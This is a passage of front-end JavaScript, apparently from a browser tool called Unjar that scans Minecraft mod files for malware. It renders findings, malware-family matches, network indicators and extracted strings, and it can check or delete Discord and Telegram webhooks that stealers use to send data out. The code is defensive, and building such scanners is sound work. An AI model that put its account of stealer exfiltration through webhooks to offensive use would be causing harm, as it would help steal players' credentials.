    const R = { overview: tabOverview, findings: tabFindings, families: tabFamilies, webhooks: tabWebhooks, network: tabNetwork, strings: tabStrings, code: tabCode, mixins: tabMixins, capabilities: tabCaps, archive: tabArchive, versions: tabVersions, metadata: tabMeta, diff: tabDiff };
    try { R[state.tab](tb, r); } catch (e) { console.error(e); tb.appendChild(h('div.empty', h('b', 'This view failed to render'), e.message)); }
    tb.classList.add('tb-in');
    tb.querySelectorAll('.cols > .stack').forEach(st => UMotion.stagger(st, 10));
    UMotion.observe(tb);
    document.title = r.file + ' · Unjar';
  }
  function loaderName(l) { return String(l).replace(/\bfabric\b/, 'Fabric').replace('quilt', 'Quilt').replace('neoforge', 'NeoForge').replace(/\bforge-legacy\b/, 'Forge (legacy)').replace(/\bforge\b/, 'Forge').replace('bukkit', 'Bukkit/Spigot').replace('paper', 'Paper').replace('velocity', 'Velocity').replace('bungeecord', 'BungeeCord').replace('library', 'Java library').replace('fabric-loader', 'Fabric Loader').replace('minecraft', 'Minecraft'); }
  function verdictSentence(r, base) {
    const fam = r.families.filter(f => !f.partial);
    const crit = r.findings.filter(f => f.sev === 'critical');
    if (fam.length) return 'Matches ' + fam.map(f => f.name).join(', ') + '. ' + base;
    if (crit.length) return crit.slice(0, 2).map(f => f.title).join(' · ') + '. ' + base;
    const note = trustNote(r); return note ? base + ' ' + note : base;
  }
  function trustNote(r) {
    const v = r.verdict, t = v.trust;
    if (!t || t.level === 'none' || v.base === v.score) return '';
    return 'Score lowered from ' + v.base + ' to ' + v.score + ' because this exact file is on Modrinth' + (t.level === 'full' ? ' under an established project.' : '. The reduction is small because ' + t.why + '.');
  }

  function openCode(target, loc) {
    state.pendingCode = { target, loc };
    if (state.tab === 'code' && state.code) { state.code.open(target, loc); state.pendingCode = null; }
    else location.hash = '#/report/code';
  }
  function locChip(l) {
    if (!l) return null;
    if (l.file) return h('span.loc', { title: l.file, on: { click: () => openCode(l.file, {}) } }, l.file);
    const label = dots(simple(l.cls)) + (l.m ? '.' + l.m + (l.m === '<clinit>' || l.m === '<init>' ? '' : '()') : l.field ? '.' + l.field : '');
    return h('span.loc', { title: dots(l.cls), on: { click: e => { e.stopPropagation(); openCode(l.cls, { method: l.m, d: l.d, find: l._find }); } } }, label);
  }
  const locsOf = (locs, find, max) => (locs || []).slice(0, max || 6).map(l => locChip(Object.assign({}, l, { _find: find })));

  // ---- overview
  function tabOverview(tb, r) {
    const left = h('div.stack'), right = h('div.stack');
    const fam = r.families.filter(f => !f.partial);
    if (fam.length) left.appendChild(h('div.callout.crit', icon('alert'), h('div', h('h4', 'Known malware: ' + fam.map(f => f.name).join(', ')), h('p', fam[0].summary)), h('div.sp'), h('a.btn.sm', { href: '#/report/families' }, 'Details')));
    if (r.iocs.webhooks.length) left.appendChild(h('div.callout.crit', icon('hook'), h('div', h('h4', r.iocs.webhooks.length + (r.iocs.webhooks.length === 1 ? ' webhook found' : ' webhooks found')), h('p.mono', { style: { fontSize: '12px', overflowWrap: 'anywhere' } }, r.iocs.webhooks[0].url)), h('div.sp'), h('a.btn.sm', { href: '#/report/webhooks' }, 'Open')));
    if (r.modrinth && r.modrinth.found) left.appendChild(h('div.callout.ok', icon('check'), h('div', h('h4', 'This exact file is published on Modrinth'), h('p', (r.modrinth.title || 'Project') + ' · ' + (r.modrinth.versionNumber || '') + (r.modrinth.downloads ? ' · ' + fmtNum(r.modrinth.downloads) + ' downloads' : '') + '. Files on Modrinth are reviewed, though review is not a guarantee.')), h('div.sp'), r.modrinth.slug ? h('a.btn.sm', { href: 'https://modrinth.com/mod/' + r.modrinth.slug, target: '_blank', rel: 'noopener' }, icon('ext'), 'Modrinth') : null));
    const imp = r.findings.find(f => f.id === 'impersonation'); if (imp) left.appendChild(h('div.callout.warn', icon('alert'), h('div', h('h4', imp.title), h('p', imp.evidence[0] && imp.evidence[0].value))));

    const top = r.findings.filter(f => f.sev !== 'info').slice(0, 7);
    left.appendChild(h('div.panel', h('div.panel-h', h('h3', 'Key findings'), h('span.sp'), h('a.btn.xs.ghost', { href: '#/report/findings' }, 'All ' + r.findings.length)),
      top.length ? h('div.flist', top.map((f, i) => findingRow(f, false, i))) : h('div.empty', h('b', 'No risky behaviour found'), 'Informational notes are on the Findings tab.')));

    const dec = (r.decrypted || []).filter(d => d.value && d.value.length > 2);
    if (dec.length) left.appendChild(h('div.panel', h('div.panel-h', h('h3', 'Decrypted strings'), h('span.tag.dec', dec.length), h('span.sp'), h('a.btn.xs.ghost', { href: '#/report/strings', on: { click: () => { state.stringsPreset = 'decrypted'; } } }, 'All strings')),
      h('div', dec.slice(0, 8).map(d => h('div.srow',
        h('div', { style: { minWidth: 0 } }, h('div.v', d.value), h('div.ev-locs', locChip({ cls: d.cls, m: d.m, _find: d.value.slice(0, 40) }))),
        h('div.t', h('span.tag' + (d.how === 'assembled' ? '.asm' : '.dec'), String(d.how || '').split(' ')[0])))))));

    left.appendChild(h('div.panel', h('div.panel-h', h('h3', 'At a glance')), h('div.statgrid', [
      ['Classes', r.stats.classes], ['Methods', r.stats.methods], ['Instructions', r.stats.instructions], ['Strings', r.stats.strings],
      ['Decrypted', r.stats.decrypted], ['Mixins', r.stats.mixins], ['Nested jars', r.stats.nested], ['Scan time', (r.stats.timeMs / 1000).toFixed(1) + ' s']
    ].map(([l, v]) => h('div', h('div.label', l), h('div.v.num', typeof v === 'number' ? fmtNum(v) : v))))));

    // right column
    const m = r.meta;
    right.appendChild(h('div.panel', h('div.panel-h', h('h3', 'Mod')), h('div.panel-b', h('div.kv',
      kvs([['Name', m.name], ['ID', m.ids.join(', ')], ['Version', m.version], ['Loader', m.loaders.length ? loaderName(m.loaders.join(' + ')) : null], ['Authors', m.authors.join(', ')], ['License', m.license], ['Side', m.environment === '*' ? 'client + server' : m.environment], ['Minecraft', m.mcRangeRaw], ['Java', r.versions.maxJava ? r.versions.maxJava + ' (class ' + r.versions.maxMajor + ')' : null], ['Names', { intermediary: 'Intermediary (Fabric)', mojang: 'Mojang', yarn: 'Yarn', srg: 'SRG', none: 'No Minecraft references' }[r.versions.namespace]]])))));
    right.appendChild(h('div.panel', h('div.panel-h', h('h3', 'Hashes')), h('div.panel-b', h('div.kv', [['MD5', r.hashes.md5], ['SHA-1', r.hashes.sha1], ['SHA-256', r.hashes.sha256], ['SHA-512', r.hashes.sha512], ['CurseForge', String(r.hashes.cfFingerprint)]].flatMap(([k, v]) => [h('div.k', k), h('div.mono', { style: { fontSize: '11.5px', display: 'flex', gap: '6px', alignItems: 'flex-start' } }, h('span', { style: { flex: 1, minWidth: 0 } }, k === 'SHA-512' ? v.slice(0, 40) + '…' : v), copyBtn(v, null, '.xs.ghost'))])))));
    const o = r.obf;
    right.appendChild(h('div.panel', h('div.panel-h', h('h3', 'Obfuscation')), h('div.panel-b',
      h('div', { style: { display: 'flex', justifyContent: 'space-between', alignItems: 'baseline' } }, h('span.label', 'Obfuscated names'), h('span.mono', o.nameScore + '%')),
      h('div.meter', { style: { marginTop: '8px', gridTemplateColumns: 'repeat(20, 1fr)', height: '8px' } }, Array.from({ length: 20 }, (_, i) => h('i', { style: i < Math.round(o.nameScore / 5) ? { background: o.nameScore > 45 ? 'var(--high)' : 'var(--fg-2)' } : {} }))),
      h('div', { style: { marginTop: '14px', display: 'flex', flexDirection: 'column', gap: '6px', fontSize: '13px' } },
        o.obfuscators.length ? o.obfuscators.map(x => h('div', h('span.tag', 'tool'), ' ', x)) : h('div.muted', 'No known obfuscator fingerprint.'),
        o.decryptors.length ? h('div.muted', o.decryptors.length + ' suspected string decryptor' + (o.decryptors.length > 1 ? 's' : '') + (r.emulator ? ' · emulator ran ' + fmtNum(r.emulator.calls || 0) + ' calls' : '')) : null,
        o.customIndy ? h('div.muted', fmtNum(o.customIndy) + ' hidden invokedynamic calls') : null))));
    const d = r.deobf; if (d && d.classes) right.appendChild(h('div.panel', h('div.panel-h', h('h3', 'Deobfuscation'), h('span.sp'), h('button.btn.xs', { on: { click: () => openDownloads() } }, icon('down'), 'Source')), h('div.panel-b',
      h('div.undo', cleanedRows(d.counts).flatMap(([n, t]) => [h('b.num', n), h('span', t)])),
      h('p.dim', { style: { fontSize: '12.5px', margin: '12px 0 0' } }, fmtNum(d.methods) + (d.methods === 1 ? ' method' : ' methods') + ' rewritten in ' + fmtNum(d.classes) + (d.classes === 1 ? ' class' : ' classes') + (d.partial ? '. The time budget ran out; remaining classes are cleaned when you open them' : '') + '.'),
      d.fingerprints.length ? h('div.undo-f', d.fingerprints.map(f => h('div', h('b', f.name), h('span', (f.sure ? '' : 'Possibly: ') + f.why)))) : null)));
    if (r.anomalies.length) right.appendChild(h('div.panel', h('div.panel-h', h('h3', 'Archive notes')), h('div.panel-b', { style: { fontSize: '12.5px', display: 'flex', flexDirection: 'column', gap: '6px' } }, r.anomalies.slice(0, 8).map(a => h('div.mono', { style: { fontSize: '11.5px', overflowWrap: 'anywhere' } }, a)))));
    tb.appendChild(h('div.cols', left, right));
  }
  const kvs = pairs => pairs.filter(([, v]) => v != null && v !== '').flatMap(([k, v]) => [h('div.k', k), h('div', String(v))]);

  // ---- findings
  function findingRow(f, open, idx) {
    const row = h('div.f.sv-' + f.sev + (open ? '.open' : ''));
    const head = h('div.f-h', { role: 'button', tabindex: '0', on: { click: () => row.classList.toggle('open'), keydown: e => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); row.classList.toggle('open'); } } } }, h('span.f-no', String(idx + 1).padStart(2, '0')), h('span.sev.' + f.sev, f.sev), h('div.f-t', f.title, h('span.cat', f.catName + (f.decrypted ? ' · from decrypted strings' : ''))), h('span.chev', icon('chev')));
    const ev = h('div.ev', (f.evidence || []).slice(0, 25).map(e => h('div.ev-row', h('div', { style: { minWidth: 0 } }, h('div.ev-v', String(e.value)), e.locs && e.locs.length ? h('div.ev-locs', locsOf(e.locs, e.ref ? simple(String(e.value)).split('.').pop() : String(e.value).slice(0, 50))) : null),
      h('div', { style: { display: 'flex', gap: '4px' } }, e.decrypted ? h('span.tag' + (e.how === 'assembled' ? '.asm' : '.dec'), e.how === 'assembled' ? 'assembled' : 'decrypted') : null, e.nested ? h('span.tag', 'nested') : null, typeof e.value === 'string' && !/^(matched|together in)/.test(e.value) ? copyBtn(e.value, null, '.xs.ghost') : null))));
    row.append(head, h('div.f-b', h('div.f-bi', h('p.desc', f.desc), f.fp ? h('p.fp', 'Can also mean: ' + f.fp) : null, ev)));
    return row;
  }
  function tabFindings(tb, r) {
    const sevs = ['critical', 'high', 'medium', 'low', 'info'];
    const on = new Set(sevs.filter(s => s !== 'info'));
    let q = '';
    const list = h('div.flist');
    const draw = () => {
      clear(list);
      const items = r.findings.filter(f => on.has(f.sev) && (!q || (f.title + ' ' + f.desc + ' ' + f.catName + ' ' + (f.evidence || []).map(e => e.value).join(' ')).toLowerCase().includes(q)));
      if (!items.length) list.appendChild(h('div.empty', h('b', 'Nothing here'), 'Try enabling more severities.'));
      items.forEach((f, i) => list.appendChild(findingRow(f, i < 2 && f.sev === 'critical', i)));
    };
    const chips = h('div.chips', sevs.map(s => { const n = r.findings.filter(f => f.sev === s).length; const c = h('button.chip' + (on.has(s) ? '.on' : ''), { on: { click: () => { on.has(s) ? on.delete(s) : on.add(s); c.classList.toggle('on'); draw(); } } }, s, h('span.c', n)); return c; }));
    tb.appendChild(h('div.panel', h('div.panel-h', chips, h('span.sp'), h('input.in', { placeholder: 'Filter findings…', style: { width: '240px' }, on: { input: e => { q = e.target.value.toLowerCase(); draw(); } } })), list));
    draw();
  }

  // ---- families
  function tabFamilies(tb, r) {
    const full = r.families.filter(f => !f.partial), part = r.families.filter(f => f.partial);
    if (!full.length) tb.appendChild(h('div.callout.ok', { style: { marginBottom: '20px' } }, icon('check'), h('div', h('h4', 'No known malware family matched'), h('p', 'Checked against ' + UFamilies.FAMILIES.length + ' families: ' + UFamilies.FAMILIES.map(f => f.name).join(', ') + '. Signatures cover strings, packages, classes, method names, constants, resources and file hashes.'))));
    for (const f of full) tb.appendChild(familyCard(f, true));
    if (part.length) { tb.appendChild(h('div.label', { style: { margin: '28px 0 12px' } }, 'Partial matches (below threshold)')); for (const f of part) tb.appendChild(familyCard(f, true)); }
  }
  function familyCard(f, withHits) {
    const def = UFamilies.FAMILIES.find(x => x.id === f.id) || f;
    return h('div.famcard', h('div.fh', h('div', h('h3', def.name), def.aliases && def.aliases.length ? h('div.al', 'Also known as ' + def.aliases.join(', ')) : null),
      h('div', { style: { textAlign: 'right' } }, f.confidence ? h('span.sev.' + ({ confirmed: 'critical', high: 'critical', medium: 'high', low: 'medium' }[f.confidence] || 'low'), f.confidence + ' confidence') : h('span.label', def.kind), f.via ? h('div.dim', { style: { fontSize: '12px', marginTop: '6px' } }, 'inside ' + f.via) : null)),
      h('div.fb', h('div', h('p', def.summary), h('div.label', { style: { marginTop: '14px' } }, (def.kind || '') + (def.firstSeen ? ' · first seen ' + def.firstSeen : '')),
        withHits && f.hits ? h('div.ev', { style: { marginTop: '14px' } }, f.hits.slice(0, 20).map(hh => h('div.ev-row', h('div', h('div.ev-v', hh.label), hh.evidence && hh.evidence.locs ? h('div.ev-locs', locsOf(hh.evidence.locs, hh.evidence.value)) : null), h('span.mono.dim', '+' + hh.w)))) : null),
        h('div.srcs', h('div.label', { style: { marginBottom: '8px' } }, 'Research'), (def.sources || []).map(s => h('a', { href: s.u, target: '_blank', rel: 'noopener' }, s.t, ' ↗')))));
  }

  // ---- webhooks
  function tabWebhooks(tb, r) {
    const hooks = r.iocs.webhooks;
    if (!hooks.length) {
      tb.appendChild(h('div.panel', h('div.empty', h('b', 'No webhooks found'), 'Unjar looked for Discord, Slack, Guilded and Telegram endpoints in plain strings, decrypted strings, concatenated strings and resource files.')));
      return;
    }
    const all = hooks.map(x => x.url).join('\n');
    tb.appendChild(h('div.callout.crit', { style: { marginBottom: '20px' } }, icon('hook'), h('div', h('h4', hooks.length + ' endpoint' + (hooks.length > 1 ? 's' : '') + ' where this file can send data'), h('p', 'Webhooks in a mod are almost always how a stealer delivers what it takes. You can check whether each is still live, and delete Discord webhooks so this copy can no longer send anything. Those requests go from your browser straight to Discord or Telegram, and only when you click.')), h('div.sp'), copyBtn(all, 'Copy all', '.sm')));
    tb.appendChild(h('div.panel', hooks.map(w => hookCard(w))));
  }
  function hookCard(w) {
    const res = h('div');
    const typeName = { discord: 'Discord webhook', 'discord-partial': 'Discord webhook (base only)', slack: 'Slack webhook', guilded: 'Guilded webhook', telegram: 'Telegram bot' }[w.type] || w.type;
    const shown = w.type === 'telegram' ? w.token : w.url;
    const actions = h('div', { style: { display: 'flex', gap: '6px', flexWrap: 'wrap' } });
    if (w.type === 'discord') {
      actions.append(h('button.btn.sm', { on: { click: () => checkDiscord(w, res) } }, icon('pulse'), 'Check status'),
        h('button.btn.sm.danger', { on: { click: () => deleteDiscord(w, res) } }, icon('trash'), 'Delete webhook'));
    }
    if (w.type === 'telegram') actions.append(h('button.btn.sm', { on: { click: () => checkTelegram(w, res) } }, icon('pulse'), 'Check bot'), copyBtn(w.url + 'getMe', 'Copy API URL', '.sm'));
    return h('div.hook',
      h('div.hook-top', icon(w.type === 'telegram' ? 'tg' : w.type.startsWith('discord') ? 'discord' : 'hook'), h('b', typeName), w.decrypted ? h('span.tag' + (w.assembled ? '.asm' : '.dec'), w.assembled ? 'assembled at runtime' : 'decrypted') : h('span.tag', 'plain string'), w.id ? h('span.mono.dim', { style: { fontSize: '11.5px' } }, 'id ' + w.id) : null),
      h('div.hook-url', h('code', shown), h('button', { on: { click: e => copy(shown, e.currentTarget) } }, icon('copy'), h('span.lbl', 'Copy'))),
      w.note ? h('p.muted', { style: { fontSize: '12.5px' } }, w.note) : null,
      h('div.hook-meta', h('span.label', 'Found in'), locsOf(w.locs, w.type === 'telegram' ? w.token : w.url.slice(0, 40))),
      actions, res);
  }
  async function checkDiscord(w, out) {
    clear(out).appendChild(h('div.hook-res', 'Checking…'));
    try {
      const resp = await fetch(w.url, { method: 'GET', referrerPolicy: 'no-referrer', credentials: 'omit' });
      if (resp.status === 200) {
        const j = await resp.json();
        const av = j.avatar ? 'https://cdn.discordapp.com/avatars/' + j.id + '/' + j.avatar + '.png?size=64' : null;
        clear(out).appendChild(h('div.hook-res.ok', av ? h('img', { src: av, alt: '', referrerPolicy: 'no-referrer' }) : null, h('b', { style: { color: 'var(--crit)' } }, 'LIVE'), '  name "' + (j.name || '') + '" · channel ' + j.channel_id + ' · server ' + j.guild_id + (j.application_id ? ' · app ' + j.application_id : '')));
      } else if (resp.status === 404) clear(out).appendChild(h('div.hook-res.gone', h('b', { style: { color: 'var(--ok)' } }, 'GONE'), '  Discord says this webhook no longer exists (deleted or never valid).'));
      else if (resp.status === 401) clear(out).appendChild(h('div.hook-res.gone', h('b', 'INVALID'), '  The token part is wrong; the webhook ID may exist but this URL cannot use it.'));
      else if (resp.status === 429) clear(out).appendChild(h('div.hook-res', 'Rate limited by Discord. Try again in a minute.'));
      else clear(out).appendChild(h('div.hook-res', 'Discord answered HTTP ' + resp.status + '.'));
    } catch (e) { clear(out).appendChild(h('div.hook-res', 'Request blocked (' + e.message + '). An ad blocker or network filter may be stopping requests to discord.com.')); }
  }
  async function deleteDiscord(w, out) {
    const ok = await confirmModal('Delete this webhook?', h('div', h('p', 'This sends a DELETE request for the webhook below directly to Discord. Once deleted, this copy of the malware can no longer post stolen data to it. It cannot be undone, and anyone who has the URL can do the same.'), h('code', { style: { display: 'block', marginTop: '12px', padding: '8px', background: 'var(--bg-in)', border: '1px solid var(--line)', overflowWrap: 'anywhere', fontSize: '11.5px' } }, w.url)), 'Delete webhook', true);
    if (!ok) return;
    clear(out).appendChild(h('div.hook-res', 'Deleting…'));
    try {
      const resp = await fetch(w.url, { method: 'DELETE', referrerPolicy: 'no-referrer', credentials: 'omit' });
      if (resp.status === 204) { clear(out).appendChild(h('div.hook-res.gone', h('b', { style: { color: 'var(--ok)' } }, 'DELETED'), '  Discord confirmed the webhook was removed.')); toast('Webhook deleted'); }
      else if (resp.status === 404) clear(out).appendChild(h('div.hook-res.gone', h('b', 'ALREADY GONE'), '  The webhook did not exist any more.'));
      else clear(out).appendChild(h('div.hook-res', 'Discord answered HTTP ' + resp.status + '. The webhook was not deleted.'));
    } catch (e) { clear(out).appendChild(h('div.hook-res', 'Request blocked (' + e.message + ').')); }
  }
  async function checkTelegram(w, out) {
    clear(out).appendChild(h('div.hook-res', 'Checking…'));
    try {
      const j = await fetch('https://api.telegram.org/bot' + w.token + '/getMe', { referrerPolicy: 'no-referrer', credentials: 'omit' }).then(x => x.json());
      if (j.ok) clear(out).appendChild(h('div.hook-res.ok', h('b', { style: { color: 'var(--crit)' } }, 'LIVE'), '  bot @' + j.result.username + ' ("' + j.result.first_name + '") · id ' + j.result.id + '. Report it to @BotSupport or abuse@telegram.org.'));
      else clear(out).appendChild(h('div.hook-res.gone', h('b', 'INVALID'), '  ' + (j.description || 'Telegram rejected the token.')));
    } catch (e) { clear(out).appendChild(h('div.hook-res', 'Request blocked (' + e.message + ').')); }
  }

  // ---- network
  function tabNetwork(tb, r) {
    const io = r.iocs;
    const sec = (title, items, render, copyAll) => h('div.panel', { style: { marginBottom: '20px' } }, h('div.panel-h', h('h3', title), h('span.tag', items.length), h('span.sp'), items.length ? copyBtn(copyAll || items.map(i => i.value).join('\n'), 'Copy all', '.xs') : null),
      items.length ? h('div.tscroll', h('table.tbl', h('tbody', items.map(render)))) : h('div.empty', 'None found'));
    const row = (i, extra) => h('tr', h('td.m', i.value, extra || null), h('td', { style: { width: '40%' } }, h('div.ev-locs', locsOf(i.locs, i.value.slice(0, 40), 3))), h('td', { style: { width: '120px', textAlign: 'right' } }, i.decrypted ? h('span.tag.dec', 'decrypted') : null, ' ', copyBtn(i.value, null, '.xs.ghost')));
    const urls = io.urls.slice().sort((a, b) => (benignUrl(a.value) ? 1 : 0) - (benignUrl(b.value) ? 1 : 0));
    tb.append(
      sec('URLs', urls, i => row(i, benignUrl(i.value) ? h('span.tag', { style: { marginLeft: '8px' } }, 'common') : null)),
      sec('Domains', io.domains.slice().sort((a, b) => (a.benign ? 1 : 0) - (b.benign ? 1 : 0)), i => row(i, i.benign ? h('span.tag', { style: { marginLeft: '8px' } }, 'common') : null)),
      sec('IP addresses', io.ips, i => row(i, i.private ? h('span.tag', { style: { marginLeft: '8px' } }, 'private') : null)),
      sec('Email addresses', io.emails, i => row(i)),
      sec('Crypto wallets', io.wallets, i => row(i)));
  }
  const benignUrl = u => /^https?:\/\/([\w-]+\.)*(github\.com|githubusercontent\.com|modrinth\.com|curseforge\.com|fabricmc\.net|quiltmc\.org|neoforged\.net|minecraftforge\.net|mojang\.com|minecraft\.net|apache\.org|w3\.org|oracle\.com|java\.com|eclipse\.org|opensource\.org|gnu\.org|spongepowered\.org|maven\.org|jitpack\.io|creativecommons\.org|json-schema\.org|google\.com|microsoft\.com|xboxlive\.com|wiki\.vg|minecraft\.wiki)(\/|$|:)/i.test(u);

  // ---- strings
  function tabStrings(tb, r) {
    const tags = ['url', 'webhook', 'telegram', 'ip', 'path', 'registry', 'command', 'secret', 'base64', 'wallet', 'email', 'class'];
    const counts = {}; for (const s of r.strings) for (const t of s.tags) counts[t] = (counts[t] || 0) + 1;
    const decN = r.strings.filter(s => s.decrypted).length;
    let active = state.stringsPreset === 'decrypted' ? 'decrypted' : null; state.stringsPreset = null;
    let q = ''; let limit = 300; let re = null;
    const list = h('div');
    const info = h('span.dim.mono', { style: { fontSize: '11.5px' } });
    const draw = () => {
      clear(list);
      const items = r.strings.filter(s => (!active || (active === 'decrypted' ? s.decrypted : s.tags.includes(active))) && (!q || (re ? re.test(s.value) : s.value.toLowerCase().includes(q))));
      info.textContent = fmtNum(items.length) + ' of ' + fmtNum(r.strings.length);
      const frag = document.createDocumentFragment();
      for (const s of items.slice(0, limit)) {
        const v = h('div.v');
        if (q && !re) { const i = s.value.toLowerCase().indexOf(q); if (i >= 0) v.append(s.value.slice(0, i), h('mark', s.value.slice(i, i + q.length)), s.value.slice(i + q.length)); else v.textContent = s.value; } else v.textContent = s.value;
        frag.appendChild(h('div.srow', h('div', { style: { minWidth: 0 } }, v, s.locs.length ? h('div.ev-locs', locsOf(s.locs, s.value.slice(0, 40), 4)) : null),
          h('div.t', s.decrypted ? h('span.tag' + (s.how === 'assembled' ? '.asm' : '.dec'), s.how === 'assembled' ? 'assembled' : 'decrypted') : null, s.tags.filter(t => t !== 'class').slice(0, 3).map(t => h('span.tag', t)), copyBtn(s.value, null, '.xs.ghost'))));
      }
      list.appendChild(frag);
      if (items.length > limit) list.appendChild(h('div', { style: { padding: '12px 14px' } }, h('button.btn.sm', { on: { click: () => { limit += 600; draw(); } } }, 'Show more (' + fmtNum(items.length - limit) + ' left)')));
      if (!items.length) list.appendChild(h('div.empty', 'No strings match'));
    };
    const chipEls = [];
    const mk = (k, label, n) => { const c = h('button.chip' + (active === k ? '.on' : ''), { on: { click: () => { active = active === k ? null : k; chipEls.forEach(x => x.classList.toggle('on', x === c && active === k)); limit = 300; draw(); } } }, label, h('span.c', n)); chipEls.push(c); return c; };
    const regexBox = h('input', { type: 'checkbox' });
    const input = h('input.in', { placeholder: 'Search strings…', style: { width: '280px' }, on: { input: e => { q = regexBox.checked ? e.target.value : e.target.value.toLowerCase(); try { re = regexBox.checked && q ? new RegExp(q, 'i') : null; input.style.borderColor = ''; } catch (err) { re = /$^/; input.style.borderColor = 'var(--crit)'; } limit = 300; draw(); } } });
    regexBox.addEventListener('change', () => input.dispatchEvent(new Event('input')));
    tb.appendChild(h('div.panel', h('div.panel-h', { style: { flexWrap: 'wrap', gap: '10px' } }, h('div.chips', decN ? mk('decrypted', 'decrypted', decN) : null, tags.filter(t => counts[t]).map(t => mk(t, t, counts[t]))), h('span.sp'), info, h('label.chk', regexBox, 'Regex'), input), list));
    draw();
  }

  // ---- code
  function tabCode(tb, r) {
    if (!state.code || state.code.report !== r) state.code = new CodeExplorer(app, r, state.scanId);
    tb.appendChild(state.code.el);
    const p = state.pendingCode; state.pendingCode = null;
    if (p) state.code.open(p.target, p.loc);
    else if (!state.code.active) {
      const first = r.classes.slice().sort((a, b) => (b.risk || 0) - (a.risk || 0))[0];
      if (first) state.code.open(first.name);
    } else state.code.renderView();
  }

  // ---- mixins
  function tabMixins(tb, r) {
    if (!r.mixins.length && !r.mixinConfigs.length) { tb.appendChild(h('div.panel', h('div.empty', h('b', 'No mixins'), 'This file does not modify Minecraft classes with Mixin.'))); return; }
    const sens = new Set(r.findings.filter(f => f.id === 'mixin-sensitive').flatMap(f => f.evidence.map(e => String(e.value).split(' → ')[0])));
    if (r.mixinConfigs.length) tb.appendChild(h('div.panel', { style: { marginBottom: '20px' } }, h('div.panel-h', h('h3', 'Mixin configs')), h('table.tbl', h('thead', h('tr', h('th', 'File'), h('th', 'Package'), h('th', 'Common / client / server'), h('th', 'Plugin'), h('th', 'Refmap'))),
      h('tbody', r.mixinConfigs.map(c => h('tr.click', { on: { click: () => openCode(c.file, {}) } }, h('td.m', c.file), h('td.m', c.package || (c.missing ? 'missing!' : '')), h('td.m', [(c.mixins || []).length, (c.client || []).length, (c.server || []).length].join(' / ')), h('td.m', c.plugin || '—'), h('td.m', c.refmap || '—')))))));
    tb.appendChild(h('div.panel', h('div.panel-h', h('h3', 'Mixin classes'), h('span.tag', r.mixins.length)), h('div.tscroll', h('table.tbl', h('thead', h('tr', h('th', 'Mixin'), h('th', 'Targets'), h('th', 'Injections'))),
      h('tbody', r.mixins.map(mx => h('tr.click', { on: { click: () => openCode(mx.cls, {}) } },
        h('td.m', sens.has(dots(mx.cls)) ? h('span.sev.high', { title: 'Targets sensitive code' }, '') : null, ' ', dots(simple(mx.cls)), h('div.dim', { style: { fontSize: '11px' } }, dots(mx.cls.slice(0, mx.cls.lastIndexOf('/'))))),
        h('td.m', mx.targets.map(t => h('div', dots(t)))),
        h('td.m', mx.injections.slice(0, 12).map(i => h('div', h('span.dim', '@' + i.kind + ' '), String(i.target).slice(0, 80), i.at ? h('span.dim', ' at ' + i.at) : null)), mx.injections.length > 12 ? h('div.dim', '+' + (mx.injections.length - 12) + ' more') : null))))))));
  }

  // ---- capabilities
  function tabCaps(tb, r) {
    const max = Math.max(1, ...r.capabilities.map(c => c.count));
    const detail = h('div.panel', { style: { marginTop: '20px' } }, h('div.empty', 'Select a capability to see where it is used.'));
    const cells = r.capabilities.map(c => {
      const lvl = c.count ? Math.max(1, Math.ceil(5 * Math.log(1 + c.count) / Math.log(1 + max))) : 0;
      const cell = h('div.cap' + (c.count ? '' : '.off'), { on: { click: () => { if (!c.count) return; $$('.cap', grid).forEach(x => x.classList.remove('sel')); cell.classList.add('sel'); showCap(c); } } },
        h('div.label', c.name), h('div.v.num', c.count ? fmtNum(c.count) : '—'), h('div.lvl', Array.from({ length: 5 }, (_, i) => h('i' + (i < lvl ? '.on' : '')))));
      return cell;
    });
    const grid = h('div.capgrid', cells);
    const showCap = c => { clear(detail).append(h('div.panel-h', h('h3', c.name), h('span.tag', c.count + ' call sites')), h('table.tbl', h('tbody', c.sites.map(s => h('tr', h('td.m', s.ref), h('td', h('div.ev-locs', locsOf(s.locs, simple(s.ref).split('.').pop(), 3)))))))); };
    tb.append(h('div.panel', h('div.panel-h', h('h3', 'What this code can do'), h('span.sp'), h('span.dim', { style: { fontSize: '12px' } }, 'Counted from bytecode call sites')), grid), detail);
  }

  // ---- archive
  function tabArchive(tb, r) {
    const ent = r.entries;
    const types = {}; ent.forEach(e => types[e.type] = (types[e.type] || 0) + 1);
    tb.appendChild(h('div.panel', { style: { marginBottom: '20px' } }, h('div.panel-h', h('h3', 'Entropy by entry'), h('span.sp'), h('span.dim', { style: { fontSize: '12px' } }, 'Bar height = bits per byte. Orange above 7.6 (packed or encrypted), red for native executables.')),
      UViz.barcode(ent, e => openCode(e.name, {}))));
    // treemap by package
    const pk = new Map();
    const pkgs = r.classes.map(c => c.name.includes('/') ? c.name.slice(0, c.name.lastIndexOf('/')) : '(default)');
    let common = pkgs.length > 1 ? pkgs.reduce((a, b) => { let i = 0; while (i < a.length && a[i] === b[i]) i++; return a.slice(0, i); }) : '';
    common = common.slice(0, common.lastIndexOf('/') + 1);
    for (const c of r.classes) { const p = c.name.includes('/') ? c.name.slice(0, c.name.lastIndexOf('/')) : '(default)'; const x = pk.get(p) || { label: dots(p.slice(common.length) || p), value: 0, risk: 0, n: 0, pkg: p }; x.value += c.size; x.risk = Math.max(x.risk, c.risk || 0); x.n++; pk.set(p, x); }
    const tmBox = h('div.treemap');
    tb.appendChild(h('div.panel', { style: { marginBottom: '20px' } }, h('div.panel-h', h('h3', 'Packages'), h('span.tag', pk.size), common ? h('span.dim.mono', { style: { fontSize: '11.5px' } }, dots(common) + '…') : null, h('span.sp'), h('span.dim', { style: { fontSize: '12px' } }, 'Area = bytecode size. Colour = highest finding severity.')), tmBox));
    requestAnimationFrame(() => UViz.treemap(tmBox, Array.from(pk.values()), it => { const c = r.classes.filter(c => c.name.startsWith(it.pkg + '/')).sort((a, b) => (b.risk || 0) - (a.risk || 0))[0]; if (c) openCode(c.name, {}); }, it => it.label + '\n' + it.n + ' classes · ' + fmtBytes(it.value)));
